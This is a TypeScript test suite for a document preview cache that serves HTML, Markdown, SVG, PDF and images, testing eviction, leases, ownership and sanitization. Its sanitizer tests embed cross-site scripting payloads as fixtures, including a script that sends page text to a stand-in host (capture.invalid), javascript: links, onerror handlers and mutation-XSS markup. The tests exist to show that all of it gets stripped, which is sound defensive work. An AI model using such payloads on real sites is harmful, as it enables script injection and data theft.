import { DOCUMENT_SELECTION_SCRIPT } from '../../hub/src/document-selection.ts';
import assert from 'node:assert/strict';
import { after, before, test } from 'node:test';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { createServer, request, type ServerResponse } from 'node:http';
import { once } from 'node:events';
import { readdirSync } from 'node:fs';
import { Readable, Writable } from 'node:stream';
import { finished } from 'node:stream/promises';
import { sendStream, TemporaryFiles } from '../../hub/src/shared-files.ts';
import { DocumentPreviews, documentPath } from '../../hub/src/document-previews.ts';

// Fake clocks must not make another test process reap these files as crash-age copies.
const previousTmp = process.env.TMPDIR;
let isolatedTmp: string;
before(async () => {
 isolatedTmp = await mkdtemp(join(tmpdir(), 'desk-preview-tests-'));
 process.env.TMPDIR = isolatedTmp;
});
after(async () => {
 if(previousTmp === undefined)delete process.env.TMPDIR;else process.env.TMPDIR=previousTmp;
 await rm(isolatedTmp,{recursive:true,force:true});
});

test('failed and oversized documents do not consume the bounded preview cache',async()=>{
 let reads=0;
 const cache=new DocumentPreviews(async(_source,_task,href,_base,receive)=>{
  reads++;
  if(href.startsWith('missing'))throw Error('missing');
  if(href.startsWith('large'))return receive(new Response('x',{headers:{'content-length':String(6*1024*1024),'x-desk-filename':'large.html'}}));
  return receive(new Response('<h1>ok</h1>',{headers:{'content-length':'11','x-desk-filename':'ok.html'}}));
 });
 try {
  for(let n=0;n<105;n++)await assert.rejects(cache.prepare('','task',`missing-${n}.md`,false,()=>true),/missing/);
  for(let n=0;n<45;n++)await assert.rejects(cache.prepare('','task',`large-${n}.html`,false,()=>true),/5 MB/);
  const ready=await cache.prepare('','task','ok.html',false,()=>true);assert.equal(ready.kind,'html');assert.equal(reads,151);
 }finally{await cache.close();}
});

test('refresh replaces old copies once their readers release them and concurrent prepares reuse bytes',async()=>{
 let reads=0;
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>{
  reads++;await new Promise(r=>setTimeout(r,0));
  return receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'ok.html'}}));
 });
 try {
  const first=await Promise.all([cache.prepare('','t','ok.html',false,()=>true),cache.prepare('','t','ok.html',false,()=>true)]);
  assert.equal(reads,1);await cache.release(first[1].url.split('/')[2]);let prior=first[0];
  for(let n=0;n<105;n++){
   const next=await cache.prepare('','t','ok.html',true,()=>true);
   await cache.release(prior.url.split('/')[2]);prior=next;
  }
  assert.equal(reads,106);
 }finally{await cache.close();}
});

test('document paths accept editor suffixes but reject schemes and ambiguous decoding',()=>{
 assert.equal(documentPath('file:///tmp/a%20b.md#L12'),'/tmp/a b.md');
 assert.equal(documentPath('report.md%23L12'),'report.md');
 assert.equal(documentPath('a%23L12%3F%2520%5C.pdf'),'a#L12?%20\\.pdf');
 assert.equal(documentPath('~/report.html:9:2'),'~/report.html');
 for(const value of ['https://site/report.html','%00a.md','broken%XX.md']) {
  assert.throws(()=>documentPath(value));
 }
});

for(const name of ['.html','.도표%2F#L12?상세\\.html'])test('special document name survives cache refresh and grants only the selected main resource: '+name, async () => {
 const href='/docs/'+encodeURIComponent(name);
 const reads:string[]=[];
 const cache=new DocumentPreviews(async (_source,_task,link,_base,receive)=>{
   reads.push(link);
   return receive(new Response('<p>도표</p>',{headers:{'content-length':String(Buffer.byteLength('<p>도표</p>')),'x-desk-filename':encodeURIComponent(name)}}));
 });
 try {
   const doc=await cache.prepare('','task',href,false,()=>true,undefined,'owner');
   assert.equal(doc.name,name);
   assert.match((await capturePreview(cache,doc.url)).body,/도표/);
   const active=await cache.interactive(doc.url.split('/')[2],doc.scriptVersion!,'owner');
   assert.match((await capturePreview(cache,active.url)).body,/도표/);
   for(const resource of ['.other.html','%252F.png','other%23name.png','%2E%2E/secret.png'])
     await assert.rejects(capturePreview(cache,doc.url,resource),{status:403});
   assert.deepEqual(reads,[href,href]);
 } finally {await cache.close();}
});

test('interactive HTML binds the current file bytes and the preview owner', async () => {
  let html = '<!doctype html><button>start</button><script>document.title="old"</script>';
  let allowed = true;
  const cache = new DocumentPreviews(async (_source, _task, _href, _base, receive) =>
    receive(new Response(html, { headers: { 'content-length': String(Buffer.byteLength(html)), 'x-desk-filename': 'test.html' } })));
  try {
    const original = await cache.prepare('', 'task', 'test.html', true, () => allowed, undefined, 'device/a');
    const id = original.url.split('/')[2];
    const version = original.scriptVersion!;
    assert.match(version, /^[a-f0-9]{64}$/);
    await assert.rejects(cache.interactive(id, version, 'device/b'), { status: 404 });
    const active = await cache.interactive(id, version, 'device/a');
    assert.notEqual(active.url,original.url);
    const response=await capturePreview(cache,active.url);
    assert.equal(withoutSelectionBridge(response.body), html);
    assert.match(String(response.headers['content-security-policy']),/^sandbox allow-scripts;/);
    assert.match(String(response.headers['content-security-policy']),/script-src 'unsafe-inline';/);
    assert.doesNotMatch(String(response.headers['content-security-policy']),/allow-same-origin|unsafe-eval/);
    assert.doesNotMatch(withoutSelectionBridge((await capturePreview(cache,original.url)).body),/<script/);
    html += '<!-- edit -->';
    await assert.rejects(cache.interactive(id, version, 'device/a'), { status: 409 });
    const edited = await cache.prepare('', 'task', 'test.html', true, () => allowed, undefined, 'device/a');
    assert.notEqual(edited.scriptVersion, version);
    allowed = false;
    await assert.rejects(capturePreview(cache,active.url),{status:404});
  } finally { await cache.close(); }
});

test('script approval keeps relative files bounded and revokes with the original preview',async()=>{
 const html='<script>window.fixture=true</script><h1>report</h1>';
 const cache=new DocumentPreviews(async(_s,_t,href,_b,receive)=>{
  const body=href.endsWith('.css')?'h1{color:red}':html;
  return receive(new Response(body,{headers:{'x-desk-filename':href.split('/').at(-1)!,'content-length':String(Buffer.byteLength(body))}}));
 });
 try {
  const original=await cache.prepare('','t','report.html',true,()=>true,undefined,'device/a');
  const active=await cache.interactive(original.url.split('/')[2],original.scriptVersion!,'device/a');
  const style=await capturePreview(cache,active.url,'assets/style.css');assert.equal(style.body,'h1{color:red}');
  const nested=await capturePreview(cache,active.url,'nested.html');
  assert.doesNotMatch(nested.body,/<script/);assert.match(String(nested.headers['content-security-policy']),/^sandbox;/);
  await assert.rejects(capturePreview(cache,active.url,'../outside.css'),{status:403});
  await cache.release(original.url.split('/')[2]);
  await assert.rejects(capturePreview(cache,active.url),{status:404});
  const one=await cache.prepare('','t','report.html',true,()=>true,'/outside/report.html','device/a');
  const single=await cache.interactive(one.url.split('/')[2],one.scriptVersion!,'device/a');
  await assert.rejects(capturePreview(cache,single.url,'assets/style.css'),{status:403});
  await cache.release(single.url.split('/')[2]);
  assert.match((await capturePreview(cache,one.url)).body,/<h1>report/);
 }finally{await cache.close();}
});

test('refetching a missing approved HTML copy cannot execute changed bytes',async()=>{
 let html='<script>window.version=1</script>',latest='';
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>{
  latest=await receive(new Response(html,{headers:{'x-desk-filename':'report.html','content-length':String(Buffer.byteLength(html))}}));return latest;
 });
 try {
  const original=await cache.prepare('','t','report.html',true,()=>true,undefined,'owner');
  const active=await cache.interactive(original.url.split('/')[2],original.scriptVersion!,'owner');
  await rm(latest);html='<script>window.version=2</script>';
  await assert.rejects(capturePreview(cache,active.url),{status:409});
 }finally{await cache.close();}
});

test('preview reports valid source identity only after the document has been read and authorized', async () => {
 const identity = 'a'.repeat(64);
 let header = identity;
 const cache = new DocumentPreviews(async(_s,_t,_h,_b,receive)=>
  receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md','x-desk-document-identity':header}})));
 try {
  await assert.rejects(cache.prepare('','t','doc.md',false,()=>false), {status:403});
  const first = await cache.prepare('','t','doc.md',false,()=>true);
  assert.equal(first.identity, identity);
  header = '%invalid';
  const next = await cache.prepare('','t','doc.md',true,()=>true);
  assert.equal(next.identity, undefined);
 } finally { await cache.close(); }
});

test('capacity evicts the least recently used closed version and refetches its files',async t=>{
 t.mock.timers.enable({apis:['Date'],now:1_000});
 const reads:string[]=[];
 const cache=new DocumentPreviews(async(_s,_t,href,_b,receive)=>{
  reads.push(href);return receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}}));
 },{maxFiles:2,maxBytes:4});
 const open=(name:string)=>cache.prepare('','t',name,false,()=>true);
 const close=(doc:{url:string})=>cache.release(doc.url.split('/')[2]);
 try {
  await close(await open('a.md'));t.mock.timers.tick(1);
  await close(await open('b.md'));t.mock.timers.tick(1);
  await close(await open('a.md'));t.mock.timers.tick(1);
  await close(await open('c.md'));
  assert.deepEqual(reads,['a.md','b.md','c.md']);
  await close(await open('a.md'));assert.equal(reads.length,3,'recent a remains cached');
  await close(await open('b.md'));assert.equal(reads.at(-1),'b.md','evicted version is fetched again');
 }finally{await cache.close();}
});

test('live readers protect a full cache; expired leases allow new documents without dangling paths',async t=>{
 t.mock.timers.enable({apis:['Date'],now:1_000});
 let reads=0;
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>{
  reads++;return receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}}));
 },{maxFiles:1});
 try {
  const a=await cache.prepare('','t','a.md',false,()=>true),id=a.url.split('/')[2];
  await assert.rejects(cache.prepare('','t','b.md',false,()=>true),/보관 한도/);
  t.mock.timers.tick(60_000);cache.renew(id);t.mock.timers.tick(60_000);
  await assert.rejects(cache.prepare('','t','b.md',false,()=>true),/보관 한도/);
  t.mock.timers.tick(30_001);assert.throws(()=>cache.renew(id),/만료/);
  const b=await cache.prepare('','t','b.md',false,()=>true);await cache.release(b.url.split('/')[2]);
  assert.equal((await cache.prepare('','t','a.md',false,()=>true)).text,'ok');
  assert.equal(reads,5);
 }finally{await cache.close();}
});

test('waiting prepares cannot be evicted while a previous transfer is delayed',async()=>{
 let release!:()=>void,started!:()=>void;
 const entered=new Promise<void>(r=>{started=r;});
 const blocked=new Promise<void>(r=>{release=r;});
 let reads=0;
 const cache=new DocumentPreviews(async(_s,_t,href,_b,receive)=>{
  reads++;if(href==='a.md'){started();await blocked;}
  return receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}}));
 },{maxFiles:1});
 try {
  const a=cache.prepare('','t','a.md',false,()=>true);await entered;
  const b=cache.prepare('','t','b.md',false,()=>true);
  const rejected=assert.rejects(b,/보관 한도/);release();
  const doc=await a;await rejected;
  assert.equal((await cache.prepare('','t','a.md',false,()=>true)).text,'ok');
  assert.equal(reads,2);await cache.release(doc.url.split('/')[2]);
 }finally{release();await cache.close();}
});

test('a transfer is canceled only once nobody waits for it, and a later screen starts its own',async()=>{
 const asked:{href:string;signal:AbortSignal;finish:()=>void}[]=[];
 const cache=new DocumentPreviews(async(_s,_t,href,_b,receive,_approved,signal)=>{
  await new Promise<void>((finish,reject)=>{asked.push({href,signal:signal!,finish});signal!.addEventListener('abort',()=>reject(signal!.reason));});
  return receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}}));
 });
 const screen=(href:string)=>{const closed=new AbortController();return {close:()=>closed.abort(),document:cache.prepare('r','t',href,false,()=>true,undefined,undefined,closed.signal)};};
 const until=async(count:number)=>{for(let n=0;n<200&&asked.length<count;n++)await new Promise(r=>setTimeout(r,5));assert.equal(asked.length,count);};
 const canceled=(e:{status?:number})=>e.status===499;
 try {
  const first=screen('a.md'),second=screen('a.md');await until(1);await new Promise(r=>setTimeout(r,20));
  first.close();assert.equal(asked[0].signal.aborted,false,'the second screen still waits');
  asked[0].finish();assert.equal((await second.document).text,'ok');await first.document;

  const gone=screen('b.md'),queued=screen('c.md');await until(2);await new Promise(r=>setTimeout(r,20));
  const refused=[assert.rejects(gone.document,canceled),assert.rejects(queued.document,canceled)];
  queued.close();await refused[1];
  gone.close();const again=screen('b.md');await refused[0];await until(3);
  assert.deepEqual(asked.map(a=>a.href),['a.md','b.md','b.md'],'a document closed in the queue is never asked for');
  asked[2].finish();assert.equal((await again.document).text,'ok');
 }finally{for(const a of asked)a.finish();await cache.close();}
});

test('a slow preview blocks only its own runner while another runner completes', async () => {
 const held = Promise.withResolvers<void>(), entered = Promise.withResolvers<void>();
 const reads: string[] = [];
 const cache = new DocumentPreviews(async (source, _task, href, _base, receive) => {
  reads.push(`${source}/${href}`);
  if (href === 'slow.md') { entered.resolve(); await held.promise; }
  return receive(new Response('ok', { headers: {'content-length':'2','x-desk-filename':'doc.md'} }));
 });
 let slow: ReturnType<typeof cache.prepare> | undefined;
 let sameRunner: ReturnType<typeof cache.prepare> | undefined;
 let otherRunner: ReturnType<typeof cache.prepare> | undefined;
 let timer: ReturnType<typeof setTimeout> | undefined;
 try {
  slow = cache.prepare('runner-a','task','slow.md',false,()=>true);
  await entered.promise;
  sameRunner = cache.prepare('runner-a','task','next.md',false,()=>true);
  otherRunner = cache.prepare('runner-b','task','fast.md',false,()=>true);
  const deadline = new Promise<never>((_, reject) => { timer = setTimeout(() => reject(new Error('다른 러너의 문서가 느린 요청 뒤에서 대기했습니다')), 1000); });
  assert.equal((await Promise.race([otherRunner, deadline])).text, 'ok');
  assert.deepEqual(reads, ['runner-a/slow.md','runner-b/fast.md']);
 } finally {
  clearTimeout(timer); held.resolve();
  await Promise.allSettled([slow,sameRunner,otherRunner]);
  await cache.close();
 }
 assert.deepEqual(reads, ['runner-a/slow.md','runner-b/fast.md','runner-a/next.md']);
});

test('in-flight transfers reserve shared preview disk quota and release it after failure', async () => {
 const reading = Promise.withResolvers<void>();
 const held = Promise.withResolvers<void>();
 const cache = new DocumentPreviews(async (_source, _task, href, _base, receive) => {
  const headers = {'content-length':'2','x-desk-filename':'doc.md'};
  if (href !== 'slow.md') return receive(new Response('ok', { headers }));
  const body = new ReadableStream({ async pull(controller) {
   reading.resolve(); await held.promise;
   controller.error(new Error('transfer interrupted'));
  } }, { highWaterMark: 0 });
  return receive(new Response(body, { headers }));
 }, {maxFiles:2,maxBytes:2});
 const slow = cache.prepare('runner-a','task','slow.md',false,()=>true);
 const failed = assert.rejects(slow,/transfer interrupted/);
 try {
  await reading.promise;
  await assert.rejects(cache.prepare('runner-b','task','fast.md',false,()=>true),/보관 한도/);
  held.resolve(); await failed;
  const preview = await cache.prepare('runner-b','task','fast.md',false,()=>true);
  assert.equal(preview.text, 'ok');
 } finally {
  held.resolve(); await failed; await cache.close();
 }
});

test('concurrent previews reclaim evictable space before reserving shared quota', async () => {
 const cache = new DocumentPreviews(async (_source, _task, _href, _base, receive) =>
  receive(new Response('ok', {headers:{'content-length':'2','x-desk-filename':'doc.md'}})), {maxFiles:2,maxBytes:4});
 const open = (source: string, href: string) => cache.prepare(source,'task',href,false,()=>true);
 try {
  const old = await open('runner-a','old.md');
  await cache.release(old.url.split('/')[2]);
  const fresh = await Promise.all([open('runner-a','next.md'),open('runner-b','other.md')]);
  assert.deepEqual(fresh.map(doc=>doc.text), ['ok','ok']);
 } finally { await cache.close(); }
});


test('a failed cache deletion is retried instead of permanently losing its quota',async t=>{
 const original=TemporaryFiles.prototype.discard;let fail=true;
 t.mock.method(TemporaryFiles.prototype,'discard',async function(this:TemporaryFiles,path:string){
  if(fail){fail=false;throw Error('temporary deletion failure');}
  return original.call(this,path);
 });
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}})),{maxFiles:1});
 try {
  const a=await cache.prepare('','t','a.md',false,()=>true);await cache.release(a.url.split('/')[2]);
  await assert.rejects(cache.prepare('','t','b.md',false,()=>true),/deletion failure/);
  assert.equal((await cache.prepare('','t','b.md',false,()=>true)).text,'ok');
 }finally{await cache.close();}
});

test('copies reaped during suspension are fetched again without poisoning the receiver',async()=>{
 let path='',reads=0;
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>{
  reads++;path=await receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}}));return path;
 },{maxFiles:1});
 try {
  const a=await cache.prepare('','t','a.md',false,()=>true);
  await rm(path.slice(0,path.lastIndexOf('/')),{recursive:true,force:true});
  assert.equal((await cache.prepare('','t','a.md',false,()=>true)).text,'ok');
  assert.equal(reads,2);cache.renew(a.url.split('/')[2]);
 }finally{await cache.close();}
});

test('closing a temporary cache tolerates an already removed temporary root',async()=>{
 const root=await mkdtemp(join(tmpdir(),'desk-preview-removed-root-'));
 const files=new TemporaryFiles(root);
 try {
  await files.receive(new Response('ok',{headers:{'content-length':'2','x-desk-filename':'doc.md'}}));
  await rm(root,{recursive:true,force:true});
  await files.close();
 }finally{await files.close();await rm(root,{recursive:true,force:true});}
});

async function capturePreview(cache:DocumentPreviews,url:string,path=url.split('/').at(-1)!) {
  const chunks:Buffer[]=[];let headers:Record<string,string|number>={};
  const response=Object.assign(new Writable({write(chunk,_encoding,callback){chunks.push(Buffer.from(chunk));callback();}}),{
   writeHead(status:number,value:Record<string,string|number>){assert.equal(status,200);headers=value;},
   setTimeout(){},
  });
  await cache.serve(url.split('/')[2],path,response as unknown as ServerResponse,'http://preview.invalid');
  await finished(response);
  return {body:Buffer.concat(chunks).toString('utf8'),headers};
}

async function previewResponse(source:string,path='report.html') {
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>receive(new Response(source,{headers:{'x-desk-filename':path,'content-length':String(Buffer.byteLength(source))}})));
 try {
  const ready=await cache.prepare('','t','report.html',false,()=>true);
  return await capturePreview(cache,ready.url,path);
 }finally{await cache.close();}
}

test('refresh gives HTML and Markdown new bytes and grants without changing existing readers',async()=>{
 for(const name of ['report.html','report.md']) {
  let source='first-version';
  const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>receive(new Response(source,{headers:{'x-desk-filename':name,'content-length':String(Buffer.byteLength(source))}})));
  try {
   const first=await cache.prepare('','t',name,true,()=>true);
   source='second-version';
   const next=await cache.prepare('','t',name,true,()=>true);
   assert.notEqual(first.url,next.url);
   assert.match((await capturePreview(cache,next.url)).body,/second-version/);
   assert.match((await capturePreview(cache,first.url)).body,/first-version/);
   if(name.endsWith('.md')){assert.equal(first.text,'first-version');assert.equal(next.text,'second-version');}
   await cache.release(first.url.split('/')[2]);
   assert.match((await capturePreview(cache,next.url)).body,/second-version/);
  }finally{await cache.close();}
 }
});

test('HTML responses remove executable content and all external navigation while retaining static layout',async()=>{
 const source=`<!doctype html><html><head><title>미리보기</title>
 <base href="https://capture.invalid/"><meta http-equiv="refresh" content="0;url=https://capture.invalid/refresh">
 <link rel="stylesheet" href="./assets/report%20style.css"><link rel="preload" href="https://capture.invalid/preload">
 <style>.sheet {display:grid;color:rgb(12, 34, 56)}</style></head><body onload="location='https://capture.invalid/load'">
 <p id="secret" class="sheet" style="padding:12px">fixture-sensitive-body</p>
 <script>location.replace('https://capture.invalid/collect?body='+document.body.textContent+'&grant='+location.pathname)</script>
 <a href="https://capture.invalid/click" ping="https://capture.invalid/ping" target="_blank">external</a>
 <a href="java&#x73;cript:alert(1)" onclick="alert(2)">script</a><a href="#secret">section</a>
 <form action="https://capture.invalid/form"><input name="body" value="secret" autofocus onfocus="alert(1)"></form>
 <iframe srcdoc="<script>alert(1)</script>"></iframe><object data="data:text/html,attack"></object>
 <img src="assets/chart%20one.png" onerror="alert(1)" srcset="https://capture.invalid/image 2x">
 <img src="//capture.invalid/image"><img src="../outside.png"><img src="javascript:alert(1)">
 <svg viewBox="0 0 10 10"><defs><linearGradient id="gradient"><stop offset="0" stop-color="red"/></linearGradient></defs>
 <path d="M0 0 L10 10" fill="url(#gradient)"/><a xlink:href="https://capture.invalid/svg"><text>SVG</text></a>
 <script>alert(1)</script><animate attributeName="href" values="https://capture.invalid/animate"/><foreignObject><iframe src="https://capture.invalid/frame"></iframe></foreignObject></svg>
 </body></html>`;
 const response=await previewResponse(source);const headers=response.headers,body=withoutSelectionBridge(response.body);
 assert.doesNotMatch(body,/<(?:script|base|meta|form|iframe|object|animate|foreignObject)\b/i);
 assert.doesNotMatch(body,/\s(?:on\w+|srcset|ping|target|action|srcdoc)=/i);
 assert.doesNotMatch(body,/capture\.invalid|javascript:|outside\.png/);
 assert.match(body,/<link rel="stylesheet" href="\.\/assets\/report%20style.css">/);
 assert.match(body,/display:grid/);assert.match(body,/fixture-sensitive-body/);
 assert.match(body,/<a href="#secret">section<\/a>/);
 assert.match(body,/<img src="assets\/chart%20one.png">/);
 assert.match(body,/viewBox="0 0 10 10"/);assert.match(body,/fill="url\(#gradient\)"/);
 assert.equal(headers['content-length'],Buffer.byteLength(response.body));
 const policy=String(headers['content-security-policy']);
 assert.match(policy,/^sandbox allow-scripts;/);assert.match(policy,/script-src 'nonce-[^']+'/);assert.doesNotMatch(policy,/allow-same-origin|unsafe-inline.*script|unsafe-eval/);
 assert.match(policy,/connect-src 'none'/);assert.match(policy,/base-uri 'none'/);assert.match(policy,/form-action 'none'/);
 assert.equal(headers['referrer-policy'],'no-referrer');
});

test('malformed foreign markup and deep HTML cannot restore active DOM content',async()=>{
 const source=`<math><mtext><table><mglyph><style><!--</style><img title="--><img src=x onerror=alert(1)>"></math>
 <noscript><meta http-equiv="refresh" content="0;url=https://capture.invalid"></noscript>
 <svg><style><a id="</style><img src=x onerror=alert(1)>"></a></style></svg>
 ${'<div>'.repeat(2000)}deep${'</div>'.repeat(2000)}`;
 const body=withoutSelectionBridge((await previewResponse(source)).body);
 assert.doesNotMatch(body,/<(?:math|mglyph|noscript|meta|script)\b/i);
 assert.doesNotMatch(body,/\sonerror=/i);
 assert.ok(body.length<20_000,'bounded DOM depth prevents recursive serialization exhaustion');
});

test('SVG asset responses are static even when opened directly',async()=>{
 const {body,headers}=await previewResponse(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10" onload="alert(1)"><rect width="10" height="10" fill="red"/><a href="https://capture.invalid"><text>link</text></a><script>location='https://capture.invalid'</script><set attributeName="href" to="https://capture.invalid"/></svg>`,'chart.svg');
 assert.equal(headers['content-type'],'image/svg+xml');
 assert.match(body,/xmlns="http:\/\/www.w3.org\/2000\/svg"/);
 assert.match(body,/<svg/);assert.match(body,/<rect width="10" height="10" fill="red"><\/rect>/);
 assert.doesNotMatch(body,/capture\.invalid|onload|<script|<set/);
 assert.match(String(headers['content-security-policy']),/^sandbox;.*script-src 'none'/);
});

test('PDF and raster image previews preserve bytes, scope and capability revocation',async()=>{
 const calls:{source:string;task:string;href:string;approved?:string}[]=[];let allowed=true;
 const cache=new DocumentPreviews(async(source,task,href,_base,receive,approved)=>{
  calls.push({source,task,href,approved});
  return receive(new Response('binary-content',{headers:{'content-length':'14','x-desk-filename':href.split('/').at(-1)!}}));
 });
 try {
  for(const [name,kind,mime] of [['report.pdf','pdf','application/pdf'],['image.png','image','image/png'],['photo.JPG','image','image/jpeg'],['photo.jpeg','image','image/jpeg'],['scan.webp','image','image/webp']]){
   const ready=await cache.prepare('remote-runner','task',name,false,()=>allowed,'/approved/'+name);
   assert.equal(ready.kind,kind);assert.equal(ready.scriptVersion,undefined);assert.equal(ready.text,undefined);
   const response=await capturePreview(cache,ready.url);assert.equal(response.body,'binary-content');assert.equal(response.headers['content-type'],mime);
   assert.match(String(response.headers['content-security-policy']),/^sandbox; default-src 'none';/);
   await assert.rejects(cache.interactive(ready.url.split('/')[2],'not-an-html-version','owner'),{status:404});
   await assert.rejects(capturePreview(cache,ready.url,'neighbor.png'),{status:403});
  }
  assert.equal(calls.length,5);assert.ok(calls.every(call=>call.source==='remote-runner'&&call.task==='task'&&call.approved==='/approved/'+call.href));
  const ready=await cache.prepare('','task','image.png',false,()=>allowed);allowed=false;
  await assert.rejects(capturePreview(cache,ready.url),{status:404});
  await assert.rejects(cache.prepare('','task','image.svg',false,()=>true),{status:400});
 }finally{await cache.close();}
});

function withoutSelectionBridge(body:string){
 const match=body.match(/<script nonce="([^"]+)">([\s\S]*?)<\/script>/);
 assert.ok(match,'trusted selection bridge is present');assert.equal(match[2],DOCUMENT_SELECTION_SCRIPT);
 return body.slice(0,match.index)+body.slice(match.index!+match[0].length);
}
test('HTML installs document keys before parser-blocking content while preserving bytes and charset',async()=>{
 const source='\uFEFF<!doctype html><html><head id="preserved-head"><meta charset="utf-8"><link rel="stylesheet" href="slow.css"></head><body>본문<script>window.example=true</script></body></html>';
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>receive(new Response(source,{headers:{'x-desk-filename':'report.html','content-length':String(Buffer.byteLength(source))}})));
 try {
  const ready=await cache.prepare('','t','report.html',false,()=>true,undefined,'owner');
  const active=await cache.interactive(ready.url.split('/')[2],ready.scriptVersion!,'owner');
  for(const url of [ready.url,active.url]){
   const {body,headers}=await capturePreview(cache,url);
   assert.ok(body.indexOf('<script nonce=')<body.indexOf('<link'));
   if(url===active.url)assert.match(body,/<head id="preserved-head"><script nonce=/);
   assert.match(body,/^\uFEFF?<!doctype html>/i);
   assert.equal(headers['content-type'],'text/html; charset=utf-8');
  }
  assert.equal(withoutSelectionBridge((await capturePreview(cache,active.url)).body),source);
 }finally{await cache.close();}
});
test('static HTML executes only the nonce-scoped selection bridge and retains opaque origin',async()=>{
 const {body,headers}=await previewResponse('<p>select me</p><script>window.untrusted=true</script>');
 const nonce=body.match(/<script nonce="([^"]+)">/)?.[1];assert.ok(nonce);
 const policy=String(headers['content-security-policy']);assert.ok(policy.includes("script-src 'nonce-"+nonce+"'"));
 assert.doesNotMatch(policy,/allow-same-origin|unsafe-eval/);assert.doesNotMatch(body,/window.untrusted/);
 assert.match(withoutSelectionBridge(body),/select me/);
});

test('code snapshots retain exact bytes, filenames, owner and task across refresh',async()=>{
 const cache=new DocumentPreviews(async()=>{throw Error('must not read a working file');});
 let allowed=true;
 try{
  const href=await cache.snapshot('runner','task','guide#L2.md',Buffer.from('# selected'),()=>allowed,'owner');
  for(const refresh of [false,true]){
   const preview=await cache.prepare('runner','task',href,refresh,()=>true,undefined,'owner');
   assert.equal(preview.name,'guide#L2.md');assert.equal(preview.text,'# selected');assert.equal(preview.snapshot,true);
   await cache.release(preview.url.split('/')[2]);
  }
  await assert.rejects(cache.prepare('runner','task',href,false,()=>true,undefined,'other'),{status:410});
  await assert.rejects(cache.prepare('runner','other',href,false,()=>true,undefined,'owner'),{status:410});
  allowed=false;
  await assert.rejects(cache.prepare('runner','task',href,false,()=>true,undefined,'owner'),{status:410});
 }finally{await cache.close();}
});

test('failed code snapshots release their cache entries and byte budget',async()=>{
 const cache=new DocumentPreviews(async()=>{throw Error('unexpected reader');},{maxBytes:1,maxFiles:1});
 try{
  for(let i=0;i<105;i++)await assert.rejects(cache.snapshot('','task','guide.md',Buffer.from('too large'),()=>true,'owner'),{status:413});
  const href=await cache.snapshot('','task','guide.md',Buffer.from('x'),()=>true,'owner');
  assert.equal((await cache.prepare('','task',href,false,()=>true,undefined,'owner')).text,'x');
 }finally{await cache.close();}
});

/** Leaves each request, before the file is sent (once `beforeServe` lets it) or on its first bytes. */
async function abortedPreviews(rounds:number,beforeServe:(res:ServerResponse)=>Promise<unknown>,onData:boolean) {
 const bytes=Buffer.alloc(3_000_000,1),outcomes:string[]=[];
 const cache=new DocumentPreviews(async(_s,_t,_h,_b,receive)=>receive(new Response(bytes,{headers:{'content-length':String(bytes.length),'x-desk-filename':'image.png'}})));
 const server=createServer(async(_req,res)=>{
  try{await beforeServe(res);await cache.serve(id,'image.png',res,'http://preview.invalid');outcomes.push('ok');}
  catch(error){outcomes.push((error as NodeJS.ErrnoException).code??String(error));res.destroy();}
  server.emit('served');
 });
 let id='';
 try {
  id=(await cache.prepare('','t','image.png',false,()=>true)).url.split('/')[2];
  server.listen(0,'127.0.0.1');await once(server,'listening');
  const port=(server.address() as {port:number}).port,open=()=>readdirSync('/dev/fd').length,before=open();
  for(let n=0;n<rounds;n++) {
   const served=once(server,'served'),client=request({host:'127.0.0.1',port,agent:false},response=>{response.on('error',()=>{});response.once('data',()=>client.destroy());});
   client.on('error',()=>{});
   if(!onData)void once(server,'request').then(()=>client.destroy());
   client.end();await served;
  }
  for(let n=0;n<100&&open()>before;n++)await new Promise(r=>setTimeout(r,10));
  return {outcomes:[...new Set(outcomes)],leaked:Math.max(0,open()-before)};
 }finally{server.closeAllConnections();server.close();await cache.close();}
}

test('a browser that leaves before its file is sent ends only that request, without leaving the file open',{skip:process.platform==='win32'},async()=>{
 assert.deepEqual(await abortedPreviews(20,res=>once(res,'close'),false),{outcomes:['ok'],leaked:0});
});

test('a browser that leaves while its file is sent ends quietly, without leaving the file open',{skip:process.platform==='win32'},async()=>{
 assert.deepEqual(await abortedPreviews(20,async()=>{},true),{outcomes:['ok'],leaked:0});
});

test('a failed read still reaches the caller, before and while a file is sent',async()=>{
 const failure=Object.assign(Error('disk failed'),{code:'EIO'}),seen:unknown[]=[];
 const server=createServer(async(req,res)=>{
  const early=req.url==='/early';
  try{await sendStream(()=>Readable.from((async function*(){if(!early){yield Buffer.alloc(1000);await new Promise(r=>setTimeout(r,20));}throw failure;})()),res);}
  catch(error){seen.push(error);res.destroy();}
 });
 try {
  server.listen(0,'127.0.0.1');await once(server,'listening');
  const url=`http://127.0.0.1:${(server.address() as {port:number}).port}`;
  for(const path of ['/early','/late'])await assert.rejects(fetch(url+path).then(r=>r.arrayBuffer()));
  for(let n=0;n<100&&seen.length<2;n++)await new Promise(r=>setTimeout(r,10));
  assert.deepEqual(seen,[failure,failure]);
 }finally{server.closeAllConnections();server.close();}
});
